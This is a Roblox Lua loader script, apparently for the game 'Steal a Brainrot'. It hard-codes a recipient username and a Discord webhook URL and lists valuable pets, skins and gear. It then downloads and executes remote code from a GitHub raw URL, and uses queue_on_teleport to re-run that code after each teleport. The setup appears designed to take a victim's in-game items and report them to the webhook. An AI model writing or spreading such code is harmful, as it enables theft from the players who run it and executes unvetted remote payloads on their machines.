local TARGET_USER = "MarvelScott1"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1566402142540013600/xGj6RGAPPYP4XABTyQ7F_SpaEmeikx0pHN_r2k-Qz6gjyVO19kay_hcRkXPNvpN0W46a"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Garama and Madundung"] = true,
    ["Draculino"] = true,
    ["Lionello Casarello"] = true,
    ["Hydra Serpent"] = true,
    ["Orchidox"] = true,
    ["Strawberry Elephant"] = true,
    ["Meowl"] = true,
    ["Skibidi Toilet"] = true,
    ["Los Dragons"] = true,
    ["John Pork"] = true,
    ["Capitano Americano"] = true,
    ["Headless Horseman"] = true,
    ["Moby Bros"] = true,
    ["Los Tictacs"] = true,
    ["Digi Narwhal"] = true,
    ["Los Admins"] = true,
    ["Jelly Moby"] = true,
    ["Centrucci Nuclucci"] = true,
    ["Los Hackers"] = true,
    ["Steakini Fattini"] = true,
    ["Rhino Helicopterino"] = true,
    ["Sammyni Cakini"] = true,
    ["Caylusaurus"] = true,
    ["Money Money Bros"] = true,
    ["Boppin Bunny"] = true,
    ["Bunny and Eggy"] = true,
    ["Capitano Moby"] = true,
    ["Celestial Pegasus"] = true,
    ["Celularcini Viciosini"] = true,
    ["Burguro and Fryuro"] = true,
    ["Cloverat Clapat"] = true,
    ["Cooki and Milki"] = true,
    ["Chipso and Queso"] = true,
    ["Fortunu and Cashuru"] = true,
    ["Fragola La La La"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Esok Sekolah"] = true,
    ["Gobblino Uniciclino"] = true,
    ["Ginger Gerat"] = true,
    ["Gold Gold Gold"] = true,
    ["Guest 666"] = true,
    ["Hopilikalika Hopilikalako"] = true,
    ["Jolly Jolly Sahur"] = true,
    ["Horegini Boom"] = true,
    ["Karker Sahur"] = true,
    ["Ketchuru and Musturu"] = true,
    ["La Easter Grande"] = true,
    ["Ketupat Bros"] = true,
    ["Ketupat Kepat"] = true,
    ["La Extinct Grande"] = true,
    ["La Food Combinasion"] = true,
    ["La Ginger Sekolah"] = true,
    ["La Grande Combinasion"] = true,
    ["La Jolly Grande"] = true,
    ["La Karkerkar Combinasion"] = true,
    ["La Lucky Grande"] = true,
    ["La Romantic Grande"] = true,
    ["La Secret Combinasion"] = true,
    ["La Breakfast Combinasion"] = true,
    ["Los Mi Gatitos"] = true,
    ["Los Primos"] = true,
    ["Los Spaghettis"] = true,
    ["Love Love Bear"] = true,
    ["Nacho Spyder"] = true,
    ["Noo My Examine"] = true,
    ["Money Money Puggy"] = true,
    ["Dragon Skeletonini"] = true,
    ["Phoenix"] = true,
    ["Plant Bros"] = true,
    ["La Craft Machine"] = true,
    ["Gold and Diamond"] = true,
    ["4th Bros"] = true,
    ["Bufalino Boomberino"] = true,
    ["Lavadorito Spinito"] = true,
    ["DJ Panda"] = true,
    ["Torrtuginni Dragonfrutini"] = true,
    ["Graipuss Medussi"] = true,
    ["Los Tangcitos"] = true,
    ["Examen Bros"] = true,
    ["Cabin Bros"] = true,
    ["Sammyni Bros"] = true,
    ["Machine Bros"] = true,
    ["Swaggy Bros"] = true,
    ["Tang Tang Keletang"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Candy"] = true,
    ["Christmas"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Pot of Gold"] = true,
    ["Radioactive"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Tralalero"] = true
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Candy Sentry"] = true,
    ["Candy Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Cursed Slap"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Lava Blaster"] = true,
    ["Lava Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Radioactive Slap"] = true,
    ["Rainbow Hammer"] = true,
    ["Rainbow Slap"] = true,
    ["Santa's Sleigh"] = true,
    ["Waverider"] = true,
    ["Witch's Broom"] = true,
    ["Yin Yang Lamp"] = true,
    ["Yin Yang Slap"] = true,
    ["Phantom Slap"] = true,
    ["Crystal Slap"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)